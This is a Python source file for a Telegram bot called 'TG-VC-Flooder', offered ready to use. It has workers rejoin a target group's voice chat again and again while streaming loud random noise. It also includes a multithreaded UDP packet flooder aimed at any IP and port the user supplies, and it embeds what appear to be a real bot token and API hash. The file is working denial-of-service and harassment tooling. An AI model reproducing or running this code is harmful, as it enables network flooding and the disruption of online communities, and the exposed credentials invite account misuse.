#!/usr/bin/env python3
# =============================================================================
#  TG-VC-FLOODER BOT  v2.0  —  full 700-line telegram bot flood engine
#  deps: pip install pyrogram pytgcalls tgcrypto colorama aiofiles
# =============================================================================

import asyncio
import os
import sys
import time
import wave
import signal
import logging
import tempfile
import threading
import statistics
import json
import hashlib
import struct
import random
import socket
import argparse
from dataclasses import dataclass, field
from typing import Optional, List, Dict, Tuple, Any
from datetime import datetime, timedelta
from pathlib import Path
from enum import Enum, auto

try:
    from pyrogram import Client, filters, enums
    from pyrogram.types import (
        Message, InlineKeyboardMarkup, InlineKeyboardButton,
        CallbackQuery, BotCommand,
    )
    from pyrogram import errors as pyro_errors
    from pytgcalls import PyTGCalls
    from pytgcalls.types import AudioPiped
    from pytgcalls.types.input_stream import AudioParameters
    from colorama import Fore, Style, init as colorama_init
except ImportError as e:
    print(f"[!] missing dep: {e}\n[*] pip install pyrogram pytgcalls tgcrypto colorama aiofiles")
    sys.exit(1)

colorama_init(autoreset=True)

# =============================================================================
#  CONSTANTS & DEFAULTS
# =============================================================================

BOT_TOKEN       = "9202579534:AAFNuAW3HEm693A0d0sWzVdvg8QKPGgZ7S0"
API_ID          = 31711500
API_HASH        = "e3bd143df4c87d04503a842a5f0fe806"
SESSION_PREFIX  = "vcflood_worker"
SESSION_DIR     = "./sessions"

AUTHORIZED_USERS: List[int] = []   # empty = all allowed

DEFAULT_THREADS        = 8
DEFAULT_BITRATE        = 512        # kbps
DEFAULT_NOISE_DURATION = 7200       # seconds
DEFAULT_REJOIN_DELAY   = 0.3        # seconds
DEFAULT_STAT_INTERVAL  = 10.0       # seconds
DEFAULT_JOIN_TIMEOUT   = 30         # seconds
DEFAULT_UDP_THREADS    = 500
DEFAULT_UDP_PAYLOAD    = 1400       # bytes
MAX_THREADS            = 50
MAX_BITRATE            = 1024

VERSION = "2.0.0"
HELP_TEXT = f"""
**🔴 TG-VC-Flooder Bot** `v{VERSION}`

**Voice Chat Commands**
`/flood <target> [t] [b]`  — start VC flood
  `target` — chat\_id / @username / invite link
  `t`      — threads (default {DEFAULT_THREADS}, max {MAX_THREADS})
  `b`      — bitrate kbps (default {DEFAULT_BITRATE}, max {MAX_BITRATE})

`/stop`         — stop active flood + cleanup
`/status`       — live stats embed
`/pause`        — pause rejoin loop (keep streams open)
`/resume`       — resume rejoin loop
`/workers`      — per-worker breakdown table
`/config`       — show active config

**UDP Flood Commands**
`/udp <ip> <port> [threads] [payload]`
`/udpstop`      — kill UDP threads (restarts bot process)

**Noise Controls**
`/noise silent`  — switch to silent payload
`/noise loud`    — switch to random noise payload
`/noise status`  — show current payload path + size

**Bot Controls**
`/ping`     — latency check
`/uptime`   — bot uptime
`/help`     — this message
`/auth`     — list authorized users (admin only)
"""

# =============================================================================
#  LOGGING
# =============================================================================

os.makedirs(SESSION_DIR, exist_ok=True)

_log_path = Path(SESSION_DIR) / "vcflood_bot.log"
_fh = logging.FileHandler(_log_path, encoding="utf-8")
_fh.setFormatter(logging.Formatter("[%(asctime)s] %(levelname)s — %(message)s", datefmt="%H:%M:%S"))
_fh.setLevel(logging.DEBUG)

_sh = logging.StreamHandler(sys.stdout)
_sh.setLevel(logging.WARNING)

logger = logging.getLogger("vcflood_bot")
logger.setLevel(logging.DEBUG)
logger.addHandler(_fh)
logger.addHandler(_sh)

# =============================================================================
#  ENUMS
# =============================================================================

class FloodState(Enum):
    IDLE     = auto()
    STARTING = auto()
    RUNNING  = auto()
    PAUSED   = auto()
    STOPPING = auto()

class NoiseMode(Enum):
    LOUD   = "loud"
    SILENT = "silent"

# =============================================================================
#  DATA CLASSES
# =============================================================================

@dataclass
class WorkerStats:
    worker_id:      int
    joins:          int   = 0
    drops:          int   = 0
    errors:         int   = 0
    reconnects:     int   = 0
    start_time:     float = field(default_factory=time.time)
    last_join_ms:   float = 0.0
    active:         bool  = False
    last_error:     str   = ""

    def uptime(self) -> float:
        return time.time() - self.start_time

    def join_rate(self) -> float:
        t = self.uptime()
        return self.joins / t if t > 0 else 0.0

    def error_rate(self) -> float:
        total = self.joins + self.errors
        return (self.errors / total * 100) if total > 0 else 0.0

    def as_row(self) -> str:
        status = "🟢" if self.active else "🔴"
        return (
            f"{status} W{self.worker_id:02d} | "
            f"joins={self.joins} errs={self.errors} "
            f"rate={self.join_rate():.2f}/s "
            f"errpct={self.error_rate():.1f}%"
        )


@dataclass
class FloodConfig:
    target:       str
    threads:      int
    bitrate:      int
    noise_path:   str
    noise_mode:   NoiseMode
    rejoin_delay: float
    timeout:      int

    def describe(self) -> str:
        return (
            f"**Config**\n"
            f"Target: `{self.target}`\n"
            f"Threads: `{self.threads}`\n"
            f"Bitrate: `{self.bitrate} kbps`\n"
            f"Noise: `{self.noise_mode.value}`\n"
            f"Rejoin delay: `{self.rejoin_delay}s`\n"
            f"Join timeout: `{self.timeout}s`"
        )


@dataclass
class UDPSession:
    ip:       str
    port:     int
    threads:  int
    payload:  int
    running:  bool      = True
    pps:      int       = 0
    total:    int       = 0
    lock:     Any       = field(default_factory=threading.Lock)

    def mbps(self) -> float:
        return (self.pps * self.payload * 8) / 1_000_000


@dataclass
class FloodSession:
    config:      FloodConfig
    stats_list:  List[WorkerStats]
    workers:     list
    task:        Optional[asyncio.Task]
    start_time:  float
    ctrl_chat:   int
    status_msg:  int
    state:       FloodState  = FloodState.STARTING
    resolved_id: int         = 0

    def elapsed(self) -> float:
        return time.time() - self.start_time

    def elapsed_str(self) -> str:
        td = timedelta(seconds=int(self.elapsed()))
        return str(td)

    def total_joins(self) -> int:
        return sum(s.joins for s in self.stats_list)

    def total_errors(self) -> int:
        return sum(s.errors for s in self.stats_list)

    def total_drops(self) -> int:
        return sum(s.drops for s in self.stats_list)

    def active_workers(self) -> int:
        return sum(1 for s in self.stats_list if s.active)

    def avg_rate(self) -> float:
        rates = [s.join_rate() for s in self.stats_list]
        return statistics.mean(rates) if rates else 0.0

    def peak_rate(self) -> float:
        rates = [s.join_rate() for s in self.stats_list]
        return max(rates) if rates else 0.0

    def build_status_text(self) -> str:
        icon = {
            FloodState.RUNNING:  "🔴",
            FloodState.PAUSED:   "⏸",
            FloodState.STOPPING: "🛑",
            FloodState.STARTING: "⚙️",
            FloodState.IDLE:     "⬛",
        }.get(self.state, "❓")

        return (
            f"{icon} **VC FLOOD — {self.state.name}**\n\n"
            f"🎯 Target:   `{self.config.target}`\n"
            f"⏱ Elapsed:  `{self.elapsed_str()}`\n"
            f"👥 Workers:  `{self.active_workers()}/{self.config.threads}`\n"
            f"📥 Joins:    `{self.total_joins()}`\n"
            f"📤 Drops:    `{self.total_drops()}`\n"
            f"❌ Errors:   `{self.total_errors()}`\n"
            f"📊 Avg rate: `{self.avg_rate():.2f} j/s`\n"
            f"🏆 Peak rate:`{self.peak_rate():.2f} j/s`\n"
            f"🔊 Mode:     `{self.config.noise_mode.value}`\n"
            f"🔗 Bitrate:  `{self.config.bitrate} kbps`"
        )

    def build_workers_text(self) -> str:
        lines = ["**Per-Worker Breakdown**\n"]
        for s in self.stats_list:
            lines.append(s.as_row())
        return "\n".join(lines)


# =============================================================================
#  NOISE GENERATOR
# =============================================================================

class NoiseGenerator:

    @staticmethod
    def _write_wav(path: str, frames_fn, duration_sec: int,
                   sr: int = 48000, ch: int = 2, sw: int = 2) -> str:
        total  = sr * duration_sec
        chunk  = sr * 10
        with wave.open(path, 'w') as wf:
            wf.setnchannels(ch)
            wf.setsampwidth(sw)
            wf.setframerate(sr)
            written = 0
            while written < total:
                n = min(chunk, total - written)
                wf.writeframes(frames_fn(n * ch * sw))
                written += n
        return path

    @staticmethod
    def generate_loud(duration_sec: int = DEFAULT_NOISE_DURATION) -> str:
        fd, path = tempfile.mkstemp(suffix=".wav", prefix="vcflood_loud_", dir=SESSION_DIR)
        os.close(fd)
        return NoiseGenerator._write_wav(path, os.urandom, duration_sec)

    @staticmethod
    def generate_silent(duration_sec: int = DEFAULT_NOISE_DURATION) -> str:
        fd, path = tempfile.mkstemp(suffix=".wav", prefix="vcflood_silent_", dir=SESSION_DIR)
        os.close(fd)
        return NoiseGenerator._write_wav(path, lambda n: b'\x00' * n, duration_sec)

    @staticmethod
    def generate_tone(freq_hz: int = 440, duration_sec: int = DEFAULT_NOISE_DURATION,
                      sr: int = 48000) -> str:
        """sine tone — stays open with minimal bandwidth"""
        import math
        fd, path = tempfile.mkstemp(suffix=".wav", prefix="vcflood_tone_", dir=SESSION_DIR)
        os.close(fd)
        ch, sw = 1, 2
        total  = sr * duration_sec
        chunk  = sr * 5
        with wave.open(path, 'w') as wf:
            wf.setnchannels(ch)
            wf.setsampwidth(sw)
            wf.setframerate(sr)
            written = 0
            while written < total:
                n   = min(chunk, total - written)
                raw = b""
                for i in range(n):
                    val = int(32767 * math.sin(2 * math.pi * freq_hz * (written + i) / sr))
                    raw += struct.pack("<h", val)
                wf.writeframes(raw)
                written += n
        return path

    @staticmethod
    def file_size_mb(path: str) -> float:
        try:
            return os.path.getsize(path) / (1024 * 1024)
        except Exception:
            return 0.0


# =============================================================================
#  TARGET RESOLVER
# =============================================================================

class TargetResolver:

    @staticmethod
    async def resolve(client: Client, raw: str) -> int:
        raw = raw.strip()
        if raw.lstrip("-").isdigit():
            return int(raw)
        if "t.me/joinchat/" in raw or "t.me/+" in raw:
            try:
                chat = await client.join_chat(raw)
                return chat.id
            except pyro_errors.UserAlreadyParticipant:
                hash_part = raw.split("/")[-1].lstrip("+")
                info = await client.get_chat(f"+{hash_part}")
                return info.id
        slug = raw.lstrip("@")
        try:
            chat = await client.get_chat(f"@{slug}")
            return chat.id
        except Exception:
            pass
        chat = await client.get_chat(raw)
        return chat.id


# =============================================================================
#  VC FLOOD WORKER
# =============================================================================

class VCFloodWorker:

    def __init__(self, worker_id: int, cfg: FloodConfig, stats: WorkerStats, session: "FloodSession"):
        self.worker_id = worker_id
        self.cfg       = cfg
        self.stats     = stats
        self.session   = session
        self.app:  Optional[Client]    = None
        self.call: Optional[PyTGCalls] = None
        self._running  = True
        self._paused   = False

    async def _boot(self) -> None:
        path      = os.path.join(SESSION_DIR, f"{SESSION_PREFIX}_{self.worker_id}")
        self.app  = Client(path, api_id=API_ID, api_hash=API_HASH)
        self.call = PyTGCalls(self.app)
        await self.app.start()
        await self.call.start()
        logger.debug(f"worker {self.worker_id}: booted")

    async def _join(self, chat_id: int) -> bool:
        t0 = time.time()
        try:
            await asyncio.wait_for(
                self.call.join_group_call(
                    chat_id,
                    AudioPiped(
                        self.cfg.noise_path,
                        AudioParameters(bitrate=self.cfg.bitrate),
                    ),
                ),
                timeout=self.cfg.timeout,
            )
            self.stats.last_join_ms = (time.time() - t0) * 1000
            return True
        except asyncio.TimeoutError:
            self.stats.errors += 1
            self.stats.last_error = "timeout"
            return False
        except pyro_errors.FloodWait as e:
            self.stats.errors += 1
            self.stats.last_error = f"floodwait {e.value}s"
            await asyncio.sleep(e.value)
            return False
        except Exception as e:
            self.stats.errors += 1
            self.stats.last_error = str(e)[:50]
            logger.debug(f"worker {self.worker_id} join error: {e}")
            return False

    async def _leave(self, chat_id: int) -> None:
        try:
            await self.call.leave_group_call(chat_id)
        except Exception:
            pass

    def pause(self)  -> None: self._paused = True
    def resume(self) -> None: self._paused = False
    def stop(self)   -> None: self._running = False

    async def run(self) -> None:
        try:
            await self._boot()
        except Exception as e:
            logger.error(f"worker {self.worker_id} boot failed: {e}")
            self.stats.last_error = f"boot: {e}"
            return

        # resolve target using this worker's own client
        try:
            chat_id = await TargetResolver.resolve(self.app, self.cfg.target)
            self.session.resolved_id = chat_id
            logger.info(f"worker {self.worker_id}: resolved → {chat_id}")
        except Exception as e:
            logger.error(f"worker {self.worker_id} resolve failed: {e}")
            self.stats.last_error = f"resolve: {e}"
            return

        while self._running:
            if self._paused:
                self.stats.active = False
                await asyncio.sleep(0.5)
                continue

            self.stats.active = True
            joined = await self._join(chat_id)

            if joined:
                self.stats.joins += 1
                await asyncio.sleep(self.cfg.rejoin_delay)
                await self._leave(chat_id)
                self.stats.drops += 1
            else:
                self.stats.active = False
                backoff = self.cfg.rejoin_delay * min(2 ** self.stats.errors, 30)
                await asyncio.sleep(min(backoff, 30))
                self.stats.reconnects += 1

        self.stats.active = False
        try:
            if self.app:
                await self.app.stop()
        except Exception:
            pass


# =============================================================================
#  UDP FLOODER (threaded)
# =============================================================================

class UDPFlooder:

    def __init__(self, udp_sess: UDPSession):
        self.sess     = udp_sess
        self._threads: List[threading.Thread] = []
        self._stat_t:  Optional[threading.Thread] = None

    def _send_loop(self) -> None:
        sock    = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        data    = os.urandom(self.sess.payload)
        target  = (self.sess.ip, self.sess.port)
        counter = 0
        while self.sess.running:
            try:
                sock.sendto(data, target)
                counter += 1
                if counter % 10000 == 0:
                    data = os.urandom(self.sess.payload)
                with self.sess.lock:
                    self.sess.pps   += 1
                    self.sess.total += 1
            except Exception:
                pass

    def _stat_reset_loop(self) -> None:
        """reset per-second counter every second"""
        while self.sess.running:
            time.sleep(1)
            with self.sess.lock:
                self.sess.pps = 0

    def start(self) -> None:
        for _ in range(self.sess.threads):
            t = threading.Thread(target=self._send_loop, daemon=True)
            t.start()
            self._threads.append(t)
        self._stat_t = threading.Thread(target=self._stat_reset_loop, daemon=True)
        self._stat_t.start()

    def stop(self) -> None:
        self.sess.running = False


# =============================================================================
#  SESSION REGISTRY
# =============================================================================

active_flood:  Dict[int, FloodSession]  = {}   # ctrl_chat → session
active_udp:    Dict[int, UDPSession]    = {}   # ctrl_chat → udp session
bot_start_time = time.time()


# =============================================================================
#  BOT INSTANCE
# =============================================================================

bot = Client(
    name      = "vcflood_bot",
    api_id    = API_ID,
    api_hash  = API_HASH,
    bot_token = BOT_TOKEN,
    workdir   = SESSION_DIR,
)


# =============================================================================
#  HELPERS
# =============================================================================

def authorized(user_id: int) -> bool:
    return not AUTHORIZED_USERS or user_id in AUTHORIZED_USERS


async def reply(msg: Message, text: str, **kwargs) -> Message:
    return await msg.reply(text, parse_mode=enums.ParseMode.MARKDOWN, **kwargs)


async def edit_or_reply(msg: Message, text: str) -> Message:
    try:
        return await msg.edit(text, parse_mode=enums.ParseMode.MARKDOWN)
    except Exception:
        return await reply(msg, text)


def stop_session(session: FloodSession) -> None:
    session.state = FloodState.STOPPING
    for w in session.workers:
        w.stop()
    if session.task and not session.task.done():
        session.task.cancel()
    # cleanup noise file
    try:
        if os.path.exists(session.config.noise_path):
            os.unlink(session.config.noise_path)
    except Exception:
        pass


def inline_kb(session: FloodSession) -> InlineKeyboardMarkup:
    if session.state == FloodState.PAUSED:
        pause_btn = InlineKeyboardButton("▶️ Resume", callback_data="resume")
    else:
        pause_btn = InlineKeyboardButton("⏸ Pause",  callback_data="pause")
    return InlineKeyboardMarkup([[
        pause_btn,
        InlineKeyboardButton("🛑 Stop", callback_data="stop"),
        InlineKeyboardButton("🔄 Refresh", callback_data="refresh"),
    ]])


async def status_update_loop(session: FloodSession) -> None:
    while session.state in (FloodState.RUNNING, FloodState.PAUSED, FloodState.STARTING):
        await asyncio.sleep(DEFAULT_STAT_INTERVAL)
        if session.state == FloodState.STOPPING:
            break
        try:
            await bot.edit_message_text(
                chat_id    = session.ctrl_chat,
                message_id = session.status_msg,
                text       = session.build_status_text(),
                parse_mode = enums.ParseMode.MARKDOWN,
                reply_markup = inline_kb(session),
            )
        except pyro_errors.MessageNotModified:
            pass
        except Exception as e:
            logger.debug(f"status update error: {e}")


async def _build_noise(mode: NoiseMode, duration: int) -> str:
    loop = asyncio.get_event_loop()
    if mode == NoiseMode.SILENT:
        fn = lambda: NoiseGenerator.generate_silent(duration)
    else:
        fn = lambda: NoiseGenerator.generate_loud(duration)
    return await loop.run_in_executor(None, fn)


# =============================================================================
#  COMMAND: /start  /help
# =============================================================================

@bot.on_message(filters.command(["start", "help"]))
async def cmd_help(_, msg: Message):
    await reply(msg, HELP_TEXT)


# =============================================================================
#  COMMAND: /ping
# =============================================================================

@bot.on_message(filters.command("ping"))
async def cmd_ping(_, msg: Message):
    t0 = time.time()
    m  = await reply(msg, "🏓 pong")
    dt = (time.time() - t0) * 1000
    await m.edit(f"🏓 Pong! `{dt:.0f}ms`")


# =============================================================================
#  COMMAND: /uptime
# =============================================================================

@bot.on_message(filters.command("uptime"))
async def cmd_uptime(_, msg: Message):
    td = timedelta(seconds=int(time.time() - bot_start_time))
    await reply(msg, f"⏱ Bot uptime: `{td}`")


# =============================================================================
#  COMMAND: /auth
# =============================================================================

@bot.on_message(filters.command("auth"))
async def cmd_auth(_, msg: Message):
    if not authorized(msg.from_user.id):
        return
    if not AUTHORIZED_USERS:
        await reply(msg, "🔓 No auth list — all users allowed.")
    else:
        ids = "\n".join(f"• `{uid}`" for uid in AUTHORIZED_USERS)
        await reply(msg, f"**Authorized Users**\n{ids}")


# =============================================================================
#  COMMAND: /flood
# =============================================================================

@bot.on_message(filters.command("flood"))
async def cmd_flood(_, msg: Message):
    if not authorized(msg.from_user.id):
        return await reply(msg, "❌ Unauthorized.")

    args = msg.command[1:]
    if not args:
        return await reply(msg, "Usage: `/flood <target> [threads] [bitrate]`")

    target  = args[0]
    threads = min(int(args[1]), MAX_THREADS) if len(args) > 1 else DEFAULT_THREADS
    bitrate = min(int(args[2]), MAX_BITRATE) if len(args) > 2 else DEFAULT_BITRATE

    # cancel any existing session for this chat
    if msg.chat.id in active_flood:
        old = active_flood.pop(msg.chat.id)
        stop_session(old)
        await reply(msg, "⚠️ Previous flood stopped.")

    wait_msg = await reply(msg, f"⚙️ Generating noise payload (`loud`, {DEFAULT_NOISE_DURATION}s)…")

    noise_path = await _build_noise(NoiseMode.LOUD, DEFAULT_NOISE_DURATION)
    size_mb    = NoiseGenerator.file_size_mb(noise_path)

    cfg = FloodConfig(
        target       = target,
        threads      = threads,
        bitrate      = bitrate,
        noise_path   = noise_path,
        noise_mode   = NoiseMode.LOUD,
        rejoin_delay = DEFAULT_REJOIN_DELAY,
        timeout      = DEFAULT_JOIN_TIMEOUT,
    )

    stats_list: List[WorkerStats]  = [WorkerStats(worker_id=i) for i in range(threads)]
    session = FloodSession(
        config     = cfg,
        stats_list = stats_list,
        workers    = [],
        task       = None,
        start_time = time.time(),
        ctrl_chat  = msg.chat.id,
        status_msg = wait_msg.id,
        state      = FloodState.STARTING,
    )

    for i, st in enumerate(stats_list):
        w = VCFloodWorker(i, cfg, st, session)
        session.workers.append(w)

    active_flood[msg.chat.id] = session

    await wait_msg.edit(
        f"✅ Payload ready (`{size_mb:.1f} MB`) — launching {threads} workers…",
        parse_mode=enums.ParseMode.MARKDOWN,
    )

    async def _run_all():
        session.state = FloodState.RUNNING
        worker_tasks  = [asyncio.create_task(w.run()) for w in session.workers]
        stat_task     = asyncio.create_task(status_update_loop(session))
        try:
            await asyncio.gather(*worker_tasks, stat_task, return_exceptions=True)
        except asyncio.CancelledError:
            pass
        finally:
            session.state = FloodState.IDLE

    session.task = asyncio.create_task(_run_all())

    # post initial status embed with inline buttons
    status_m = await bot.send_message(
        msg.chat.id,
        session.build_status_text(),
        parse_mode   = enums.ParseMode.MARKDOWN,
        reply_markup = inline_kb(session),
    )
    session.status_msg = status_m.id


# =============================================================================
#  COMMAND: /stop
# =============================================================================

@bot.on_message(filters.command("stop"))
async def cmd_stop(_, msg: Message):
    if not authorized(msg.from_user.id):
        return

    session = active_flood.pop(msg.chat.id, None)
    if not session:
        return await reply(msg, "⬛ No active flood.")

    stop_session(session)

    await reply(
        msg,
        f"🛑 **Flood stopped**\n\n"
        f"Total joins:  `{session.total_joins()}`\n"
        f"Total drops:  `{session.total_drops()}`\n"
        f"Total errors: `{session.total_errors()}`\n"
        f"Duration:     `{session.elapsed_str()}`\n"
        f"Avg rate:     `{session.avg_rate():.2f} j/s`"
    )


# =============================================================================
#  COMMAND: /status
# =============================================================================

@bot.on_message(filters.command("status"))
async def cmd_status(_, msg: Message):
    session = active_flood.get(msg.chat.id)
    if not session:
        return await reply(msg, "⬛ No active flood.")
    await reply(msg, session.build_status_text(), reply_markup=inline_kb(session))


# =============================================================================
#  COMMAND: /pause  /resume
# =============================================================================

@bot.on_message(filters.command("pause"))
async def cmd_pause(_, msg: Message):
    session = active_flood.get(msg.chat.id)
    if not session:
        return await reply(msg, "⬛ No active flood.")
    session.state = FloodState.PAUSED
    for w in session.workers:
        w.pause()
    await reply(msg, "⏸ Flood paused — streams held open.")


@bot.on_message(filters.command("resume"))
async def cmd_resume(_, msg: Message):
    session = active_flood.get(msg.chat.id)
    if not session:
        return await reply(msg, "⬛ No active flood.")
    session.state = FloodState.RUNNING
    for w in session.workers:
        w.resume()
    await reply(msg, "▶️ Flood resumed.")


# =============================================================================
#  COMMAND: /workers
# =============================================================================

@bot.on_message(filters.command("workers"))
async def cmd_workers(_, msg: Message):
    session = active_flood.get(msg.chat.id)
    if not session:
        return await reply(msg, "⬛ No active flood.")
    await reply(msg, session.build_workers_text())


# =============================================================================
#  COMMAND: /config
# =============================================================================

@bot.on_message(filters.command("config"))
async def cmd_config(_, msg: Message):
    session = active_flood.get(msg.chat.id)
    if not session:
        return await reply(msg, "⬛ No active flood.")
    await reply(msg, session.config.describe())


# =============================================================================
#  COMMAND: /noise
# =============================================================================

@bot.on_message(filters.command("noise"))
async def cmd_noise(_, msg: Message):
    if not authorized(msg.from_user.id):
        return

    args    = msg.command[1:]
    session = active_flood.get(msg.chat.id)

    if not args or args[0] == "status":
        if not session:
            return await reply(msg, "⬛ No active flood.")
        size = NoiseGenerator.file_size_mb(session.config.noise_path)
        return await reply(
            msg,
            f"🔊 Noise mode: `{session.config.noise_mode.value}`\n"
            f"📁 Path: `{session.config.noise_path}`\n"
            f"💾 Size: `{size:.1f} MB`"
        )

    mode_str = args[0].lower()
    if mode_str not in ("silent", "loud"):
        return await reply(msg, "Usage: `/noise silent|loud|status`")

    if not session:
        return await reply(msg, "⬛ No active flood — start one first.")

    new_mode = NoiseMode.SILENT if mode_str == "silent" else NoiseMode.LOUD
    wait_m   = await reply(msg, f"⚙️ Generating `{mode_str}` payload…")

    old_path = session.config.noise_path
    new_path = await _build_noise(new_mode, DEFAULT_NOISE_DURATION)

    session.config.noise_path  = new_path
    session.config.noise_mode  = new_mode
    for w in session.workers:
        w.cfg = session.config

    try:
        if old_path != new_path and os.path.exists(old_path):
            os.unlink(old_path)
    except Exception:
        pass

    size = NoiseGenerator.file_size_mb(new_path)
    await wait_m.edit(f"✅ Switched to `{mode_str}` payload (`{size:.1f} MB`)")


# =============================================================================
#  COMMAND: /udp
# =============================================================================

@bot.on_message(filters.command("udp"))
async def cmd_udp(_, msg: Message):
    if not authorized(msg.from_user.id):
        return

    args = msg.command[1:]
    if len(args) < 2:
        return await reply(msg, "Usage: `/udp <ip> <port> [threads] [payload_bytes]`")

    ip      = args[0]
    port    = int(args[1])
    threads = int(args[2]) if len(args) > 2 else DEFAULT_UDP_THREADS
    payload = int(args[3]) if len(args) > 3 else DEFAULT_UDP_PAYLOAD

    if msg.chat.id in active_udp:
        active_udp[msg.chat.id].running = False

    sess    = UDPSession(ip=ip, port=port, threads=threads, payload=payload)
    flooder = UDPFlooder(sess)
    flooder.start()
    active_udp[msg.chat.id] = sess

    await reply(
        msg,
        f"🌊 **UDP Flood started**\n\n"
        f"Target:  `{ip}:{port}`\n"
        f"Threads: `{threads}`\n"
        f"Payload: `{payload}B`\n\n"
        f"Use `/udpstatus` for live pps • `/udpstop` to kill"
    )


# =============================================================================
#  COMMAND: /udpstatus
# =============================================================================

@bot.on_message(filters.command("udpstatus"))
async def cmd_udpstatus(_, msg: Message):
    sess = active_udp.get(msg.chat.id)
    if not sess:
        return await reply(msg, "⬛ No active UDP flood.")
    await reply(
        msg,
        f"🌊 **UDP Status**\n\n"
        f"Target:  `{sess.ip}:{sess.port}`\n"
        f"PPS:     `{sess.pps}`\n"
        f"Mbps:    `{sess.mbps():.2f}`\n"
        f"Total:   `{sess.total}` packets\n"
        f"Threads: `{sess.threads}`"
    )


# =============================================================================
#  COMMAND: /udpstop
# =============================================================================

@bot.on_message(filters.command("udpstop"))
async def cmd_udpstop(_, msg: Message):
    sess = active_udp.pop(msg.chat.id, None)
    if not sess:
        return await reply(msg, "⬛ No active UDP flood.")
    sess.running = False
    await reply(
        msg,
        f"⛔ UDP flood stopped\n"
        f"Total packets sent: `{sess.total}`"
    )


# =============================================================================
#  INLINE BUTTON CALLBACKS
# =============================================================================

@bot.on_callback_query()
async def cb_handler(_, cq: CallbackQuery):
    if not authorized(cq.from_user.id):
        return await cq.answer("❌ Unauthorized", show_alert=True)

    data    = cq.data
    chat_id = cq.message.chat.id
    session = active_flood.get(chat_id)

    if data == "refresh":
        if not session:
            return await cq.answer("No active session.", show_alert=True)
        try:
            await cq.message.edit_text(
                session.build_status_text(),
                parse_mode   = enums.ParseMode.MARKDOWN,
                reply_markup = inline_kb(session),
            )
        except Exception:
            pass
        await cq.answer("Refreshed.")

    elif data == "pause":
        if not session:
            return await cq.answer("No active session.", show_alert=True)
        session.state = FloodState.PAUSED
        for w in session.workers:
            w.pause()
        await cq.answer("⏸ Paused")
        try:
            await cq.message.edit_reply_markup(inline_kb(session))
        except Exception:
            pass

    elif data == "resume":
        if not session:
            return await cq.answer("No active session.", show_alert=True)
        session.state = FloodState.RUNNING
        for w in session.workers:
            w.resume()
        await cq.answer("▶️ Resumed")
        try:
            await cq.message.edit_reply_markup(inline_kb(session))
        except Exception:
            pass

    elif data == "stop":
        if not session:
            return await cq.answer("No active session.", show_alert=True)
        active_flood.pop(chat_id, None)
        stop_session(session)
        await cq.answer("🛑 Stopped", show_alert=True)
        try:
            await cq.message.edit_text(
                f"🛑 **Flood stopped via button**\n\n"
                f"Joins: `{session.total_joins()}` | "
                f"Errors: `{session.total_errors()}` | "
                f"Duration: `{session.elapsed_str()}`",
                parse_mode = enums.ParseMode.MARKDOWN,
            )
        except Exception:
            pass


# =============================================================================
#  BOT STARTUP — register commands
# =============================================================================

async def set_commands() -> None:
    cmds = [
        BotCommand("flood",     "Start VC flood"),
        BotCommand("stop",      "Stop active flood"),
        BotCommand("status",    "Live stats"),
        BotCommand("pause",     "Pause rejoin loop"),
        BotCommand("resume",    "Resume rejoin loop"),
        BotCommand("workers",   "Per-worker breakdown"),
        BotCommand("config",    "Show active config"),
        BotCommand("noise",     "Switch noise mode"),
        BotCommand("udp",       "Raw UDP flood"),
        BotCommand("udpstatus", "UDP flood stats"),
        BotCommand("udpstop",   "Stop UDP flood"),
        BotCommand("ping",      "Latency check"),
        BotCommand("uptime",    "Bot uptime"),
        BotCommand("help",      "Show help"),
    ]
    await bot.set_bot_commands(cmds)
    logger.info("bot commands registered")


# =============================================================================
#  ENTRY POINT
# =============================================================================

async def _pre_startup(client: Client) -> None:
    await set_commands()
    print(f"{Fore.GREEN}[+] TG-VC-Flooder Bot v{VERSION} running{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] sessions dir: {SESSION_DIR}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] log: {_log_path}{Style.RESET_ALL}")


def main() -> None:
    os.makedirs(SESSION_DIR, exist_ok=True)
    bot.on_ready = _pre_startup
    bot.run()


if __name__ == "__main__":
    main()